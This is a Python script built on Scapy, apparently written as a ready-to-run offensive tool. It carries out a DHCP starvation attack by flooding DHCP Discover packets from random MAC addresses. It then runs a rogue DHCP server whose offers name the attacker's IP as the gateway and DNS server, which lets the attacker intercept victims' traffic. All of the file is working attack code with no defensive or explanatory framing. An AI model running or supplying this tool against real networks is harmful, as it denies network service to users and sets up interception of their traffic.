from scapy.all import *
import random
import time
import threading
# Display my name
print("DHCP Starvation Attack Script - Created by Harsh Kanojia")
# Prompt for configuration details
interface = input("Enter network interface (e.g., eth0, ens33): ")
dhcp_server_ip = input("Enter DHCP server IP (e.g., 192.168.100.6): ")
attacker_ip = input("Enter attacker IP (e.g., 192.168.100.4): ")
client_mac = input("Enter client MAC address (e.g., 00:16:17:2A:3B:4C, or press Enter to skip): ") or "00:00:00:00:00:01"
# Generate random MAC address for starvation
def random_mac():
    return ":".join(["{:02x}".format(random.randint(0, 255)) for _ in range(6)])
# Send DHCP Discover with random MAC
def send_dhcp_discover():
    while True:
        mac = random_mac()
        ether = Ether(src=mac, dst="ff:ff:ff:ff:ff:ff")
        ip = IP(src="0.0.0.0", dst="255.255.255.255")
        udp = UDP(sport=68, dport=67)
        bootp = BOOTP(chaddr=mac, xid=random.randint(1, 1000000))
        dhcp = DHCP(options=[("message-type", "discover"), "end"])
        packet = ether / ip / udp / bootp / dhcp
        sendp(packet, iface=interface, verbose=0)
        print(f"Sent DHCP Discover with MAC: {mac}")
        time.sleep(0.1)  # Adjust delay to control flood speed
# Rogue DHCP server to offer malicious IP
def rogue_dhcp_server():
    conf.checkIPaddr = False  # Disable IP check for Scapy
    def handle_dhcp(pkt):
        if DHCP in pkt and pkt[DHCP].options[0][1] == 1:  # DHCP Discover
            print("Received DHCP Discover, sending malicious offer")
            mac = pkt[Ether].src
            ether = Ether(dst=mac)
            ip = IP(src=attacker_ip, dst="255.255.255.255")
            udp = UDP(sport=67, dport=68)
            bootp = BOOTP(op=2, yiaddr="192.168.100.200", siaddr=attacker_ip, giaddr="0.0.0.0", chaddr=mac, xid=pkt[BOOTP].xid)
            dhcp = DHCP(options=[("message-type", "offer"),
                                 ("server_id", attacker_ip),
                                 ("lease_time", 3600),
                                 ("subnet_mask", "255.255.255.0"),
                                 ("router", attacker_ip),
                                 ("name_server", attacker_ip),
                                 "end"])
            packet = ether / ip / udp / bootp / dhcp
            sendp(packet, iface=interface, verbose=0)
            print(f"Sent malicious DHCP Offer to {mac}")
    sniff(filter="udp and (port 67 or 68)", prn=handle_dhcp, iface=interface)
# Main function
def main():
    print("Starting DHCP Starvation Attack...")
    starvation_thread = threading.Thread(target=send_dhcp_discover)
    starvation_thread.daemon = True
    starvation_thread.start()
    print("Press Enter to stop starvation and start rogue DHCP server...")
    input()
    print("Starting Rogue DHCP Server...")
    rogue_dhcp_server()
if __name__ == "__main__":
    main()
